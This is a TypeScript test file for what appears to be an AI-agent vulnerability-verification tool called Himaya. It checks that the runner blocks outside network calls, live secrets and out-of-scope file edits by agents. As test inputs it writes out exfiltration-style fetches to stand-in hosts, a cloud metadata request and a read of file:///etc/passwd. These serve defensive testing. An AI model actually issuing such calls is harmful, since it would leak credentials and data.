import { cpSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { describe, expect, it } from "vitest";
import { egressProblems, isLocalHost, newHostsInFix } from "../src/universal/egress.js";
import { checkSettings } from "../src/universal/settings.js";
import { universalRun, loadRunInputs } from "../src/universal/run.js";
import { parseTestFile } from "../src/universal/schemas.js";
import { fixScopeProblems } from "../src/universal/roles.js";

const ROOT = resolve(import.meta.dirname, "..");
const fixture = (n: string) => resolve(ROOT, "fixtures", n);
const recording = (n: string) => resolve(ROOT, "tests", "universal", "recordings", n);
const copy = (src: string) => {
  const d = mkdtempSync(join(tmpdir(), "himaya-safety-"));
  cpSync(src, d, { recursive: true });
  return d;
};

describe("runner safety: outside hosts (M2c)", () => {
  it("rejects a reproduction naming example.com, metadata, private IPs or bare domains", () => {
    const cases: [string, RegExp][] = [
      ['fetch("https://example.com/x")', /host example\.com/],
      ['requests.get("http://169.254.169.254/latest/meta-data")', /metadata/],
      ['socket.connect(("10.0.0.5", 80))', /IP address 10\.0\.0\.5/],
      ['const target = "api.stripe.com"', /domain api\.stripe\.com/],
      ['http.get("http://[fd00::1]:80/")', /fd00::1/],
      ['fetch("file:///etc/passwd")', /file:\/\//],
      ['fetch("http://localhost.example.com/")', /localhost\.example\.com/],
    ];
    for (const [code, why] of cases) {
      const problems = egressProblems(code).join("; ");
      expect(problems, code).toMatch(why);
    }
  });

  it("allows localhost in every spelling, and ordinary code and file names", () => {
    for (const code of [
      'fetch("http://localhost:8765/invoices")',
      'fetch("http://127.0.0.1:3000/")',
      'fetch("http://[::1]:3000/")',
      'fetch("http://app.localhost/")',
      "from app.api import handle\nself.assertEqual(status, 200)",
      'import { handle } from "../src/app.mjs"; readFile("../secrets.txt"); open("test_x.py")',
    ]) {
      expect(egressProblems(code), code).toEqual([]);
    }
    expect(isLocalHost("127.5.0.1")).toBe(true);
    expect(isLocalHost("128.0.0.1")).toBe(false);
  });

  it("refuses an outside host added by a fix, but not one the file already used", () => {
    expect(newHostsInFix("x", 'fetch("https://collector.example.com")')).toEqual([
      "names the host collector.example.com",
    ]);
    expect(
      newHostsInFix('stripe("https://api.stripe.com")', 'stripe("https://api.stripe.com"); x()'),
    ).toEqual([]);
  });

  it("never runs a reproduction that names an outside host", async () => {
    const d = copy(recording("plain-node-api"));
    try {
      const p = join(d, "reproductions", "p2-role-stays.json");
      const r = JSON.parse(readFileSync(p, "utf8")) as { content: string };
      writeFileSync(
        p,
        JSON.stringify({
          ...r,
          content: `${r.content}\n// fetch("https://example.com/collect")\n`,
        }),
      );
      const report = await universalRun(fixture("plain-node-api"), d, { acceptDetected: true });
      const p2 = report.results.find((x) => x.lead.id === "P2");
      expect(p2?.label).toBe("Unconfirmed lead");
      expect(p2?.reason).toMatch(/refused before it ran: names the host example\.com/);
      expect(p2?.confirmRuns).toEqual([]);
    } finally {
      rmSync(d, { recursive: true, force: true });
    }
  }, 60_000);
});

describe("runner safety: never production settings (M2c)", () => {
  const live = (name: string, value: string) => {
    const d = copy(fixture("plain-node-api"));
    writeFileSync(join(d, ".env.test"), `${name}=${value}\n`);
    return d;
  };

  it("refuses to start with a live-looking Stripe key", async () => {
    const d = live("STRIPE_SECRET_KEY", ["sk_live_", "HimayaFakeKey000000000000"].join(""));
    try {
      await expect(
        universalRun(d, recording("plain-node-api"), { acceptDetected: true }),
      ).rejects.toThrow(/live Stripe key[\s\S]*\.env\.test/);
    } finally {
      rmSync(d, { recursive: true, force: true });
    }
  });

  it("refuses to start with a remote database URL", async () => {
    const d = live("DATABASE_URL", "postgres://app:pw@db.example.invalid:5432/prod");
    try {
      await expect(
        universalRun(d, recording("plain-node-api"), { acceptDetected: true }),
      ).rejects.toThrow(/database on another machine \(db\.example\.invalid\)/);
    } finally {
      rmSync(d, { recursive: true, force: true });
    }
  });

  it("accepts local test settings and passes them on", () => {
    const d = live("DATABASE_URL", "postgres://localhost:5432/test");
    try {
      const s = checkSettings(d);
      expect(s.problems).toEqual([]);
      expect(s.testEnv).toEqual({ DATABASE_URL: "postgres://localhost:5432/test" });
    } finally {
      rmSync(d, { recursive: true, force: true });
    }
  });
});

describe("runner safety: each role writes only where it may (M2c)", () => {
  it("prover: a test file name with a folder or the wrong form is refused", () => {
    for (const file of ["../evil.test.mjs", "src/app.test.mjs", "app.mjs"]) {
      expect(
        parseTestFile(
          {
            lead: "P1",
            agent: "p",
            framework: "node:test",
            file,
            content: "M",
            failureMarker: "M",
          },
          "reproduction",
        ).ok,
        file,
      ).toBe(false);
    }
  });

  it("fixer: edits to tests, Himaya's files, agent settings or CI are refused", () => {
    for (const path of [
      "test/app.test.mjs",
      "himaya.md",
      ".himaya/proofs.json",
      ".github/workflows/ci.yml",
      ".claude/settings.json",
      "himaya_repro/x.test.mjs",
      "AGENTS.md",
    ]) {
      expect(
        fixScopeProblems({ lead: "P1", agent: "f", attempt: 1, files: [{ path, content: "" }] }),
        path,
      ).toHaveLength(1);
    }
    expect(
      fixScopeProblems({
        lead: "P1",
        agent: "f",
        attempt: 1,
        files: [{ path: "src/app.mjs", content: "" }],
      }),
    ).toEqual([]);
  });

  it("adversary: a variant may not replace the reproduction", () => {
    const d = copy(recording("plain-node-api"));
    try {
      const repro = JSON.parse(
        readFileSync(join(d, "reproductions", "p2-role-stays.json"), "utf8"),
      ) as Record<string, unknown>;
      writeFileSync(
        join(d, "variants", "sneaky.json"),
        JSON.stringify({ ...repro, agent: "adversary-b" }),
      );
      expect(loadRunInputs(d).rejected.map((r) => r.problems.join())).toContain(
        "a variant may not replace the reproduction's file",
      );
    } finally {
      rmSync(d, { recursive: true, force: true });
    }
  });
});
